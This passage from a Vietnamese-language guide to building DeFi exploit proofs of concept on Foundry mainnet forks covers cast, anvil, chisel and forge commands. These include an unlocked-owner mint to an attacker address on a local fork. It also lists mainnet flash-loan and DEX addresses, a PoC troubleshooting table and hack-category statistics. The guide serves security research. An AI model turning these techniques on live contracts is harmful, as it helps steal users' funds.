cast call 0xCONTRACT "functionName(uint256)(bool)" 12345 --rpc-url https://eth.llamarpc.com

# Lấy giá trị ô lưu trữ
cast storage 0xCONTRACT 0 --rpc-url https://eth.llamarpc.com

# Giải mã calldata
cast 4byte-decode 0xabcdef12...

# Truy vết giao dịch để tái hiện khai thác từ mã băm giao dịch
cast run 0xTX_HASH --rpc-url https://eth.llamarpc.com

# Tính keccak256
cast keccak "DISTRIBUTOR_ROLE"

# Kiểm tra địa chỉ có vai trò hay không
cast call 0xCONTRACT "hasRole(bytes32,address)(bool)" \
  $(cast keccak "DISTRIBUTOR_ROLE") \
  0xADMIN_ADDRESS \
  --rpc-url https://eth.llamarpc.com

# Lấy nhật ký sự kiện
cast logs --address 0xCONTRACT --from-block 18000000 --to-block 18001000 \
  "Transfer(address,address,uint256)"
```

**Anvil fork cục bộ:**

```bash
# Khởi động bản fork cục bộ
anvil --fork-url $MAINNET_RPC_URL --fork-block-number 18000000

# Tạo bản fork với tài khoản mở khóa để kiểm thử thủ công
anvil --fork-url $MAINNET_RPC_URL --fork-block-number 18000000 --unlocked 0xADMIN_ADDRESS

# Gửi giao dịch từ tài khoản đã mở khóa trong môi trường thử
cast send 0xCONTRACT "mint(address,uint256)" 0xATTACKER 1000000000000000000 \
  --unlocked --from 0xOWNER \
  --rpc-url http://127.0.0.1:8545
```

**Chisel REPL thử biểu thức:**

```bash
chisel
# Trong REPL:
!fork $MAINNET_RPC_URL 18000000
keccak256("DISTRIBUTOR_ROLE")
interface ITarget { function owner() external view returns (address); }
ITarget(0xCONTRACT).owner()
!exit
```

**Các cờ Forge:**

```bash
forge test --match-test testExploit -v      # Chỉ hiển thị đạt/không đạt
forge test --match-test testExploit -vv     # Hiển thị thêm kết quả console.log
forge test --match-test testExploit -vvv    # Hiển thị thêm truy vết cho kiểm thử thất bại
forge test --match-test testExploit -vvvv   # Hiển thị MỌI truy vết, kể cả kiểm thử đạt

--fork-url $MAINNET_RPC_URL
--fork-block-number 18000000
--match-path test/Exploit.sol
--match-contract ExploitPoC
--gas-report
forge test --watch   # Chạy lại khi tệp thay đổi
forge coverage       # Báo cáo độ bao phủ kiểm thử
```

**Địa chỉ mainnet thường dùng trong mẫu:**

```solidity
// Các token
address constant USDC    = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant USDT    = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
address constant DAI     = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
address constant WETH    = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
address constant WBTC    = 0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599;
address constant stETH   = 0xae7ab96520DE3A18E5e111B5EaAb095312D7fE84;
address constant wstETH  = 0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0;

// Nguồn cung cấp khoản vay nhanh
address constant BALANCER_VAULT  = 0xBA12222222228d8Ba445958a75a0704d566BF2C8;
address constant AAVE_V3_POOL    = 0x87870Bca3F3fD6335C3F4ce8392D69350B4fA4E2;
address constant MORPHO          = 0xBBBBBbbBBb9cC5e90e3b3Af64bdAF62C37EEFFCb;

// Sàn giao dịch phi tập trung (DEX)
address constant UNISWAP_V3_ROUTER = 0xE592427A0AEce92De3Edee1F18E0157C05861564;
address constant UNISWAP_V2_ROUTER = 0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D;

// Địa chỉ Aave V3
address constant AAVE_V3_POOL_ADDRESSES_PROVIDER = 0x2f39d218133AFaB8F2B819B1066c7E434Ad94E9e;

// Nguồn giá ETH/USD của Chainlink
address constant ETH_USD_FEED = 0x5f4eC3Df9cbd43714FE2740f5E3616155c5b8419;
```

Đối chiếu chain, contract và block của từng địa chỉ; không dùng địa chỉ mainnet cho fork chain khác chỉ vì cùng tên token.

## Lỗi PoC thường gặp

| Lỗi | Nguyên nhân cần xem | Cách xử lý |
|---|---|---|
| RPC fork lỗi | URL/biến môi trường/quota/block không đúng | Kiểm tra .env, source đúng shell và RPC |
| deal token không có tác dụng | Storage token không chuẩn | Xem slot bằng cast storage; setup không làm sai invariants |
| prank vẫn bị từ chối | Có thể code dùng tx.origin hoặc điều kiện khác | Khi đúng kịch bản, startPrank(user,user) mô phỏng cả hai; không bỏ check tùy ý |
| Test không dùng fork | Chưa create/select fork hoặc thiếu --fork-url | Kiểm tra setup và flag thực tế |
| assertGt không đạt | Sai logic/block/địa chỉ/decimals | Log từng bước và kiểm tra trả nợ/phí |
| Out of gas | Lặp nhiều/gọi đắt hoặc giới hạn test | Nguồn gợi --gas-limit 50000000; txGasPrice(0) chỉ giảm giá gas mô phỏng, không sửa thiếu gas thực thi |
| Selector sai | Interface khác ABI | Lấy ABI xác minh bằng Etherscan/cast |
| Allowance thiếu | Chưa approve đúng spender/token | Đặt approve theo setup hợp lệ, không cấp quyền nạn nhân mà attacker không có |

## Tần suất nguồn tổng hợp DeFiHackLabs 2021–2025

| Nhóm | Tỷ lệ nguồn ghi | Flash loan | Ví dụ thiệt hại nguồn nêu |
|---|---|---|---|
| Oracle/giá | 32% | Có | Mango $117M |
| Logic nghiệp vụ | 28% | Thường | Belt $6.2M |
| Quyền | 19% | Không | Ronin $625M |
| Reentrancy | 8% | Một số | Curve $70M |
| Flash loan/governance | 4% | Có | Beanstalk $182M |
| Tràn số | 3% | Tùy | Cetus $223M |
| Chữ ký/replay | 3% | Không | Wormhole $320M |
| Fee-on-transfer | 1% | Một số | Nhiều trường hợp |
| ERC4626 | 1% | Thường | ResupplyFi $1.8M theo bảng này |
| External call tùy ý | 1% | Không | LI.FI $10.7M |

Nguồn còn nêu 83% exploit dùng flash loan và gọi là “vốn không tốn phí”; hiểu là vốn không cần giữ lâu, **vẫn có phí/gas/điều kiện trả**. Số liệu/cách nhóm thuộc nguồn và có thể khác chương khác, không phải xác suất tìm lỗi ở giao thức bất kỳ.

→ ĐỌC TIẾP: [05-triage-report-examples.md](05-triage-report-examples.md)
